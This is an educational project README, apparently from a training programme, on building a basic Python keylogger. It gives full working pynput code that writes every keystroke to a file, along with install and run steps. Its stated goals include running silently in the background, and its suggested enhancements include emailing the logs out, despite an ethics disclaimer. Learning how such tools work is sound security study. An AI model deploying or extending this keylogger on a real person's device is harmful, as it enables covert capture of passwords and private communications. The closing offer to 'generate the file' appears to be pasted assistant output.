
---

# 🖥️ Task 04 — Basic Keylogger Program

*A SkillCraft Technology Project*

---

## 📘 Overview

This task involves building a **basic keylogger program** that records every key pressed on the keyboard and saves it into a file.
The aim is to understand how event listeners work in Python and how keystrokes can be captured in real-time.

Your program should focus on:

* 📝 Capturing keystrokes
* 💾 Storing them safely into a log file
* ▶ Running silently in the background (basic level)

---

## ⚠️ Ethical & Legal Disclaimer

A keylogger can be a **dangerous tool** if misused.
This project is strictly for:

* ✔ Educational use
* ✔ Cybersecurity training
* ✔ Understanding how logging works

🔴 **Never use a keylogger on someone’s device without their explicit permission.**
Doing so is illegal and unethical.

---

## 🧠 How a Keylogger Works

A keylogger listens to keyboard events using a system-level input hook.
Whenever a key is pressed:

* The program detects the event
* Extracts the key name
* Writes/save it to a file (e.g., `log.txt`)

Most keyloggers use libraries like:

* `pynput`
* `keyboard`

---

## 🚀 Features to Implement

Your keylogger should:

* ✔ Detect every key pressed
* ✔ Log normal letters (a–z, A–Z)
* ✔ Log numbers (0–9)
* ✔ Log special keys (Enter, Space, Backspace, etc.)
* ✔ Save keystrokes to a text file
* ✔ Run continuously until manually stopped

---

## 💻 Sample Python Code (Basic Keylogger)

```python
from pynput.keyboard import Listener

log_file = "keylog.txt"

def write_to_file(key):
    key = str(key).replace("'", "")

    # Handle special keys
    if key == "Key.space":
        key = " "
    elif key == "Key.enter":
        key = "\n"
    elif "Key" in key:
        key = f"<{key}>"

    with open(log_file, "a") as file:
        file.write(key)

def on_press(key):
    write_to_file(key)

# Start listening
with Listener(on_press=on_press) as listener:
    listener.join()
```

---

## 📝 Example Output (keylog.txt)

```
h e l l o  <Key.backspace>  hello world
```

---

## 🛠️ How to Run

1️⃣ Install the required library

```bash
pip install pynput
```

2️⃣ Run the file

```bash
python keylogger.py
```

3️⃣ Type anything on your keyboard
The keystrokes will be recorded in **keylog.txt**.

---

## 🎯 Optional Enhancements

* 🔐 Add timestamp for each keystroke
* 🧹 Add log cleanup / rotation
* 📤 Send logs to email (for training only)
* 🎨 Build a GUI using Tkinter
* 🛑 Add a hotkey to stop logging

---

## 📜 License

This project is developed under **SkillCraft Technology** for educational and ethical cybersecurity learning.

---

If you want, I can also generate a **downloadable README.md file**, just say:
👉 *"Generate the file"*
